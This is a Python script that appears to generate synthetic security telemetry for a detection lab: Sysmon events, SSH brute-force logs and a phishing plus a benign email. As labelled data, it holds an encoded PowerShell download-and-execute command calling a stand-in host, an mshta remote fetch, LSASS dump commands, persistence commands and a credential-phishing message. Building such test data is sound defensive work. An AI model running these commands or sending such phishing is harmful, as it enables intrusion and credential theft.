"""Generate realistic Windows Sysmon, Linux SSH auth logs, and .eml samples.

All IP addresses use RFC 5737 documentation blocks (192.0.2.0/24,
198.51.100.0/24, 203.0.113.0/24) and reserved .example domains so all
telemetry is completely safe for public GitHub portfolios.
"""

from __future__ import annotations

import base64
import json
from email.message import EmailMessage
from pathlib import Path

BASE_DIR = Path(__file__).resolve().parent.parent
SAMPLE_DIR = BASE_DIR / "sample-data"
EMAIL_DIR = SAMPLE_DIR / "emails"


def _ps_b64(cmd: str) -> str:
    return base64.b64encode(cmd.encode("utf-16le")).decode("ascii")


def build_sysmon_events() -> list[dict]:
    """Return mixed attack and benign Windows Sysmon events."""
    encoded_payload = _ps_b64(
        "IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-check.example/stage2.ps1')"
    )
    return [
        # --- Benign baseline noise (should NOT alert) ---
        {
            "timestamp": "2026-12-25T08:02:14Z",
            "host": "WKSTN-FIN-01",
            "user": "CORP\\aarav.sharma",
            "source": "sysmon",
            "event_id": 1,
            "parent_image": "C:\\Windows\\explorer.exe",
            "image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            "command_line": "\"WINWORD.EXE\" /n \"Q4_Budget.docx\"",
            "label": "benign",
        },
        {
            "timestamp": "2026-12-25T08:11:40Z",
            "host": "WKSTN-IT-04",
            "user": "NT AUTHORITY\\SYSTEM",
            "source": "sysmon",
            "event_id": 1,
            "parent_image": "C:\\Program Files (x86)\\Microsoft Intune Management Extension\\Microsoft.Management.Services.IntuneWindowsAgent.exe",
            "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "command_line": "powershell.exe -ExecutionPolicy Bypass -File C:\\ProgramData\\Intune\\compliance_check.ps1",
            "label": "benign_fp_candidate",
        },
        {
            "timestamp": "2026-12-25T08:18:05Z",
            "host": "WKSTN-DEV-02",
            "user": "CORP\\priya.nair",
            "source": "sysmon",
            "event_id": 10,
            "source_image": "C:\\Windows\\System32\\MsMpEng.exe",
            "target_image": "C:\\Windows\\System32\\lsass.exe",
            "granted_access": "0x1010",
            "label": "benign_fp_candidate",
        },
        {
            "timestamp": "2026-12-25T08:25:19Z",
            "host": "WKSTN-DEV-02",
            "user": "CORP\\priya.nair",
            "source": "sysmon",
            "event_id": 1,
            "parent_image": "C:\\Windows\\System32\\cmd.exe",
            "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "command_line": "powershell.exe -Command Get-Service | Select-Object -First 5",
            "label": "benign",
        },
        # --- Attack Chain 1: Phishing macro -> Encoded PowerShell -> Persistence -> LSASS Dump ---
        {
            "timestamp": "2026-12-25T09:14:22Z",
            "host": "WKSTN-FIN-01",
            "user": "CORP\\aarav.sharma",
            "source": "sysmon",
            "event_id": 1,
            "parent_image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "command_line": f"powershell.exe -NoP -W Hidden -EncodedCommand {encoded_payload}",
            "dst_ip": "198.51.100.88",
            "domain": "cdn-update-check.example",
            "label": "attack_t1566_t1059",
        },
        {
            "timestamp": "2026-12-25T09:15:08Z",
            "host": "WKSTN-FIN-01",
            "user": "CORP\\aarav.sharma",
            "source": "sysmon",
            "event_id": 1,
            "parent_image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "image": "C:\\Windows\\System32\\schtasks.exe",
            "command_line": "schtasks.exe /create /tn \"OneDriveSyncHelper\" /tr \"powershell.exe -W Hidden -File C:\\Users\\aarav.sharma\\AppData\\Local\\Temp\\sync.ps1\" /sc onlogon /f",
            "label": "attack_t1053",
        },
        {
            "timestamp": "2026-12-25T09:15:44Z",
            "host": "WKSTN-FIN-01",
            "user": "CORP\\aarav.sharma",
            "source": "sysmon",
            "event_id": 13,
            "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "target_object": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\AudioDriverUpdate",
            "details": "C:\\Users\\Public\\updater.exe",
            "label": "attack_t1547",
        },
        {
            "timestamp": "2026-12-25T09:17:12Z",
            "host": "WKSTN-FIN-01",
            "user": "CORP\\aarav.sharma",
            "source": "sysmon",
            "event_id": 10,
            "source_image": "C:\\Users\\Public\\procdump64.exe",
            "target_image": "C:\\Windows\\System32\\lsass.exe",
            "granted_access": "0x1FFFFF",
            "label": "attack_t1003",
        },
        {
            "timestamp": "2026-12-25T09:17:35Z",
            "host": "WKSTN-FIN-01",
            "user": "CORP\\aarav.sharma",
            "source": "sysmon",
            "event_id": 1,
            "parent_image": "C:\\Windows\\System32\\cmd.exe",
            "image": "C:\\Windows\\System32\\rundll32.exe",
            "command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 648 C:\\Users\\Public\\lsass.dmp full",
            "label": "attack_t1003",
        },
        # --- Additional suspicious Excel spawn on HR endpoint ---
        {
            "timestamp": "2026-12-25T10:04:11Z",
            "host": "WKSTN-HR-03",
            "user": "CORP\\meera.kulkarni",
            "source": "sysmon",
            "event_id": 1,
            "parent_image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
            "image": "C:\\Windows\\System32\\mshta.exe",
            "command_line": "mshta.exe http://invoice-secure-portal.example/doc.hta",
            "dst_ip": "192.0.2.77",
            "domain": "invoice-secure-portal.example",
            "label": "attack_t1566",
        },
    ]


def build_ssh_auth_logs() -> list[dict]:
    """Return realistic SSH authentication events (brute force + benign logins)."""
    events: list[dict] = [
        # Normal admin logins (should NOT alert)
        {
            "timestamp": "2026-12-25T07:50:10Z",
            "host": "prod-web-01",
            "source": "sshd",
            "event_type": "ssh_accepted_login",
            "user": "devops",
            "src_ip": "10.10.1.15",
            "raw": "Accepted publickey for devops from 10.10.1.15 port 52411 ssh2",
            "label": "benign",
        },
        {
            "timestamp": "2026-12-25T08:30:02Z",
            "host": "prod-web-01",
            "source": "sshd",
            "event_type": "ssh_failed_login",
            "user": "rohan",
            "src_ip": "10.10.2.44",
            "raw": "Failed password for rohan from 10.10.2.44 port 50120 ssh2",
            "label": "benign_typo",
        },
        {
            "timestamp": "2026-12-25T08:30:18Z",
            "host": "prod-web-01",
            "source": "sshd",
            "event_type": "ssh_accepted_login",
            "user": "rohan",
            "src_ip": "10.10.2.44",
            "raw": "Accepted password for rohan from 10.10.2.44 port 50124 ssh2",
            "label": "benign_typo",
        },
    ]

    # Attack Chain 2: External brute force followed by successful login!
    targeted_users = ["root", "admin", "ubuntu", "deploy", "root", "backup", "svc_web"]
    for idx, user in enumerate(targeted_users):
        sec = 10 + idx * 14
        minute = 40 + (sec // 60)
        events.append(
            {
                "timestamp": f"2026-12-25T09:{minute:02d}:{sec % 60:02d}Z",
                "host": "prod-web-01",
                "source": "sshd",
                "event_type": "ssh_failed_login",
                "user": user,
                "src_ip": "203.0.113.45",
                "raw": f"Failed password for invalid user {user} from 203.0.113.45 port {41000 + idx} ssh2",
                "label": "attack_t1110",
            }
        )

    # Successful login after brute force!
    events.append(
        {
            "timestamp": "2026-12-25T09:42:12Z",
            "host": "prod-web-01",
            "source": "sshd",
            "event_type": "ssh_accepted_login",
            "user": "backup",
            "src_ip": "203.0.113.45",
            "raw": "Accepted password for backup from 203.0.113.45 port 41099 ssh2",
            "label": "attack_t1110_success",
        }
    )

    return events


def write_sample_emails() -> None:
    """Create 1 phishing .eml and 1 legitimate .eml sample."""
    EMAIL_DIR.mkdir(parents=True, exist_ok=True)

    # Phishing sample
    phish = EmailMessage()
    phish["From"] = "PayPal Security <alerts@paypa1-verify.example>"
    phish["Reply-To"] = "support-desk@invoice-secure-portal.example"
    phish["To"] = "aarav.sharma@company.example"
    phish["Subject"] = "URGENT: Your corporate payment account is suspended — verify immediately"
    phish["Date"] = "Fri, 25 Dec 2026 09:10:03 +0000"
    phish["Authentication-Results"] = (
        "mx.company.example; spf=fail smtp.mailfrom=paypa1-verify.example; "
        "dkim=fail header.d=paypa1-verify.example; dmarc=fail action=quarantine"
    )
    phish["Received"] = "from mail-relay.paypa1-verify.example ([192.0.2.77]) by mx.company.example with ESMTPS"
    phish.set_content(
        "Dear Customer,\n\n"
        "Your account has been suspended due to unusual login activity.\n"
        "Please verify your password within 24 hours to avoid permanent termination:\n\n"
        "http://paypa1-verify.example/login?session=verify-9921\n"
        "Backup invoice portal: http://invoice-secure-portal.example/reset\n\n"
        "Thank you,\nBilling Security Team\n"
    )
    # Add a simulated suspicious double-extension attachment payload (harmless text bytes)
    phish.add_attachment(
        b"REM Benign SOC Lab simulated attachment placeholder\n",
        maintype="application",
        subtype="octet-stream",
        filename="Invoice_Q4_2026.pdf.docm",
    )
    (EMAIL_DIR / "phish_urgent_account.eml").write_bytes(phish.as_bytes())

    # Benign sample
    benign = EmailMessage()
    benign["From"] = "HR Operations <hr@company.example>"
    benign["To"] = "aarav.sharma@company.example"
    benign["Subject"] = "Holiday Schedule Reminder — December 2026"
    benign["Date"] = "Fri, 25 Dec 2026 07:30:00 +0000"
    benign["Authentication-Results"] = (
        "mx.company.example; spf=pass smtp.mailfrom=company.example; "
        "dkim=pass header.d=company.example; dmarc=pass"
    )
    benign["Received"] = "from mail.company.example ([10.10.0.25]) by mx.company.example with ESMTPS"
    benign.set_content(
        "Hi Team,\n\n"
        "This is a friendly reminder of the upcoming holiday office hours.\n"
        "Please reach out to HR if you have any questions.\n\n"
        "Best regards,\nHR Operations\n"
    )
    (EMAIL_DIR / "benign_hr_reminder.eml").write_bytes(benign.as_bytes())


def generate_all() -> dict[str, Path]:
    """Write all sample datasets to sample-data/."""
    SAMPLE_DIR.mkdir(parents=True, exist_ok=True)
    sysmon_path = SAMPLE_DIR / "sysmon_events.json"
    ssh_path = SAMPLE_DIR / "ssh_auth_events.json"

    sysmon_path.write_text(json.dumps(build_sysmon_events(), indent=2), encoding="utf-8")
    ssh_path.write_text(json.dumps(build_ssh_auth_logs(), indent=2), encoding="utf-8")
    write_sample_emails()

    return {
        "sysmon": sysmon_path,
        "ssh": ssh_path,
        "emails_dir": EMAIL_DIR,
    }


if __name__ == "__main__":
    paths = generate_all()
    print(f"[+] Generated sample telemetry in {SAMPLE_DIR}:")
    for name, path in paths.items():
        print(f"    - {name}: {path}")
